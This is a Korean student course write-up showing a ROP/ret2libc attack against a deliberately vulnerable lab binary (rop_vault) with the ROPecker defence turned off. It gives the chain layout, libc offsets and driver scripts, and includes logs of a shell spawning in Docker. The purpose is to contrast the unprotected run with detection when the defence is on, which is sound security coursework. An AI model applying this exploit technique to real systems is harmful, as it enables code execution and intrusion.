# 보호 없을 때 공격이 성공하는 장면 (이슈 #13 4번 · 안세진·송유진)

조교 12주차 공통 지적: "보호가 없을 때 공격이 실제로 성공하는 장면을 함께 제시".
여기서는 ROPecker 판정(보호)을 **끄고**(= gdb 추적 없이 그냥 실행) 수업 교재 바이너리
rop_vault(6주차 실습, 일부러 취약하게 만든 대상)를 공격 입력으로 돌려, ROP 체인이
제어 흐름을 장악하는 장면을 남긴다. 두 가지로 보인다.

| 방법 | 환경 | 보이는 것 | 쓰임 |
|---|---|---|---|
| 1. qemu 환경 시연 | 수집과 같은 qemu-user(`-seed 1`) | 제어 흐름 탈취 → execve 경로 도달(셸 전환은 qemu 한계로 미완) | 재현성·트레이스와 같은 환경 |
| 2. 네이티브 leak 기반 | 네이티브 amd64 리눅스 | **실제 /bin/sh 가 떠서 명령 실행** | 조교가 원한 '실제 성공 장면' |

판정(보호)을 켜면 두 공격 모두 **execve 이전에 ROP 로 탐지되어 멈춘다**(f2-violation:
연쇄 18 로 ROP, execve 전에 중단). 피해가 제거된다. 이 대비가 핵심이다.

---

## 방법 1 — qemu 환경 시연 (제어 흐름 탈취까지)

- 입력: f2-violation 과 같은 ROP 체인(execve "/bin/sh")에 셸이 읽을 명령을 이어 붙임.
  - `collect/make_attack_demo.py` → `attack-demo.txt` (execve argv=NULL)
  - `collect/make_attack_full.py` → `attack-full.txt` (write gadget 으로 .bss 에
    argv=["/bin/sh", NULL] 세팅 후 execve)
- 실행: `collect/run_attack.sh <이름>` — run.sh 와 같은 시작 상태(env -i, -seed 1,
  -L target/sysroot)에서 **gdbstub·gdb 를 빼고** qemu 로 그냥 실행(= 보호 없음).
- 출력: `traces/real/<이름>.attack.txt`

결과(Windows + Docker, amd64 컨테이너의 qemu-user):

```
=====================================================
        VaultGuard RTL Appliance  (Week06 ROP)
=====================================================
 [hint] libc anchor (stdout) : 0x4000a5e780
 [hint] '/bin/sh' string     : 0x404060
payload > qemu: uncaught target signal 11 (Segmentation fault) - core dumped
```

- 정상이라면 `payload >` 에서 입력을 받은 뒤 **정상 로직으로 복귀**해야 한다. 그러나
  입력 직후 실행이 execve 경로로 넘어갔다 = **ROP 체인이 제어 흐름을 장악**했다.
- 스텝 단위 증거는 트레이스에 있다: 같은 체인을 수집하면 끝 행이 `syscall:59`(execve
  도달)다(`traces/real/f2-violation.jsonl.gz`, 12주차).
- **왜 셸은 안 떴나(qemu-user 의 한계):** qemu-user 는 게스트의 execve("/bin/sh")를
  호스트 `/bin/sh` 재실행으로 넘기는데, 재현성용 `env -i`·`-seed 1`·`-L sysroot` 환경에서
  그 전환(새 바이너리의 동적 링킹)이 완결되지 않아 signal 11 로 죽는다. 공격이 성립하지
  않는다는 뜻이 아니라 **수집 환경의 제약**이다. 그래서 실제 셸은 방법 2로 보인다.

---

## 방법 2 — 네이티브 amd64, leak 기반 (실제 셸)

qemu 의 고정 주소(0x4000843000)는 qemu 전용이라 그냥 네이티브로 돌리면 libc 가 다른 곳에
올라가 어긋난다. 대신 **프로그램이 스스로 출력하는 leak**(`[hint] libc anchor` =
`_IO_2_1_stdout_` 주소)으로 libc base 를 런타임에 계산해 체인을 만든다(leak 기반 ret2libc).
ASLR 이 켜져 있어도 맞고, execve 대신 libc `system("/bin/sh")`를 불러 셸을 안정적으로 띄운다.

- 드라이버: `collect/exploit_shell.py`
  1. 대상을 sysroot glibc 2.35 로 띄우고(leak·gadget 오프셋이 그 libc 기준),
  2. 출력에서 `_IO_2_1_stdout_` 주소를 읽어 `libc_base = anchor − 0x21b780` 계산,
  3. `'A'×72 + [정렬 ret] + pop rdi; ret + "/bin/sh"(0x404060) + system` 체인을
     **정확히 256바이트**로 패딩(= vuln 의 `read(0, buf, 256)` 가 삼키는 양)하고,
  4. 그 뒤에 무해한 명령(echo·id·uname·exit)을 붙여 보낸다. read 는 256바이트만
     삼키므로 명령은 셸 몫으로 남아 셸에서 실행된다.
- 명령은 무해한 확인용뿐이다(파괴적 명령 없음). 대상은 로컬 rop_vault 하나뿐이다.

**실행 — 한 줄(환경 자동 선택):**

```bash
bash collect/run_shell_demo.sh        # → traces/real/attack-shell.attack.txt
```

이 스크립트는 환경을 보고 알아서 고른다. 직접 돌리려면 `python3 collect/exploit_shell.py`.

- **윈도우(x86-64 데스크탑):** 가장 안정적이다. WSL2(amd64) 안에서 저장소를 받아 위 한 줄을
  돌리면 네이티브로 실행돼 셸이 뜬다. WSL2 가 없으면 Docker Desktop(WSL2 백엔드)으로도 된다.
  윈도우 네이티브 파이썬(PowerShell/cmd)에서는 안 된다(리눅스 ELF 라서).
- **macOS(Apple Silicon):** 네이티브 x86-64 가 없어 Docker `--platform linux/amd64` 로 돈다.
  **Docker Desktop(또는 OrbStack) 설정에서 "Use Rosetta for x86/amd64 emulation" 을 켜야** 셸이
  뜬다(qemu 에뮬레이션이면 방법 1처럼 execve 에서 막힐 수 있다). 스크립트가 Docker 경로를 자동 선택한다.
- **CI(ubuntu-latest):** amd64 네이티브라 그대로 된다.
- 어디서도 못 돌릴 때(계산 로직만 점검): `python3 collect/exploit_shell.py --selftest` — x86-64 없이
  맥에서도 되고, leak→base·체인·주소·명령 무해성을 확인한다(실제 셸은 안 띄움).
- 성공하면 로그(`traces/real/attack-shell.attack.txt`)에 셸이 실행한 명령 출력이 남는다:
  배너·힌트 뒤 `payload >` 다음에 `=== PWNED BY ROP: shell is running ===`, `id`·
  `uname -a` 결과, `=== end of attacker commands ===` 가 찍힌다.

### 실제 수집 결과 (2026-11-29)

macOS(Apple Silicon)에서 OrbStack Docker `--platform linux/amd64`(Rosetta 켬)로
`bash collect/run_shell_demo.sh` 를 돌려 실제로 수집한 로그 전문이다
(`traces/real/attack-shell.attack.txt`):

```text
[leak] _IO_2_1_stdout_ = 0x7fffff7b3780  → libc_base = 0x7fffff598000
[chain] system(0x7fffff5e8d00) rdi="/bin/sh"(0x404060) align=1
=====================================================
        VaultGuard RTL Appliance  (Week06 ROP)
=====================================================
 [hint] libc anchor (stdout) : 0x7fffff7b3780
 [hint] '/bin/sh' string     : 0x404060
payload > === PWNED BY ROP: shell is running ===
uid=0(root) gid=0(root) groups=0(root)
Linux f39acbe993e9 7.2.12-orbstack-00394-gbecdd6130068 #1 SMP PREEMPT x86_64 GNU/Linux
=== end of attacker commands ===
```

- **제어 흐름 탈취 확인:** `payload >` 로 입력을 받은 직후 정상 로직 대신 공격자
  명령(`=== PWNED ... ===`·`id`·`uname`)이 실행됐다 = ROP 체인이 `system("/bin/sh")`
  로 실제 셸을 띄웠다.
- **주소 일관성(직접 확인):** 로그의 leak 값으로 `anchor − 0x21b780 == libc_base`,
  `system == libc_base + 0x50d00` 가 성립한다(ASLR 하에서도 런타임 계산이 맞음).
- `uid=0(root)` 는 **Docker 컨테이너의 기본 사용자가 root** 이기 때문이다(ROP 로 권한을
  상승시킨 게 아니라, 취약 프로세스가 돌던 컨텍스트 그대로 셸을 얻은 것). hostname·커널
  문자열(`orbstack`)이 수집 환경을 보여 준다.
- 실행 명령은 무해한 확인용(echo·id·uname·exit)뿐이고, 대상은 로컬 rop_vault 하나뿐이다.

### 같은 공격의 다른 OS 재현 (Windows/WSL2)

같은 브랜치를 Windows 데스크탑에서 받아 Docker Desktop(WSL2 백엔드)의 amd64 컨테이너에서
`bash collect/run_shell_demo.sh traces/real/attack-shell.wsl.attack.txt` 로 돌려도 셸이 떴다.
실행 전 `SHA256SUMS` 로 rop_vault·로더·libc 해시가 일치함을 확인했다
(로그 전문: `traces/real/attack-shell.wsl.attack.txt`):

```text
[leak] _IO_2_1_stdout_ = 0x71fafb1ba780  → libc_base = 0x71fafaf9f000
[chain] system(0x71fafafefd00) rdi="/bin/sh"(0x404060) align=1
payload > === PWNED BY ROP: shell is running ===
uid=0(root) gid=0(root) groups=0(root)
Linux 78e5a27339b3 6.18.33.1-microsoft-standard-WSL2 ... x86_64 GNU/Linux
=== end of attacker commands ===
```

- **ASLR 독립 재현:** libc base 가 macOS(`0x7fffff598000`)와 Windows/WSL2(`0x71fafaf9f000`)에서
  서로 다르지만, 두 환경 모두 `anchor − 0x21b780 == base`·`system == base + 0x50d00` 가
  성립하고 셸이 떴다. leak 기반 ret2libc 라 ASLR 이 켜져 있어도 매 실행 주소만 달라질 뿐
  재현된다.
- no-PIE 라 `/bin/sh`(0x404060)·배너는 두 환경에서 동일하다.

---

## 결론

- **보호 없음:** 방법 2에서 ROP 체인이 `system("/bin/sh")`로 실제 셸을 띄우고 공격자
  명령이 실행된다(방법 1은 같은 체인이 execve 경로까지 제어를 넘김). → 공격 성공.
- **보호 있음(ROPecker):** 같은 공격 입력이 execve/`system` 에 닿기 전에 gadget 연쇄로
  탐지되어 멈춘다(f2-violation 연쇄 18). → 피해 제거.
- 방법 1의 qemu execve 한계와 방법 2의 실행 환경 제약(네이티브 amd64 필요)은 14주차
  보고서의 "원논문/실제 환경과의 차이"에 기록한다.
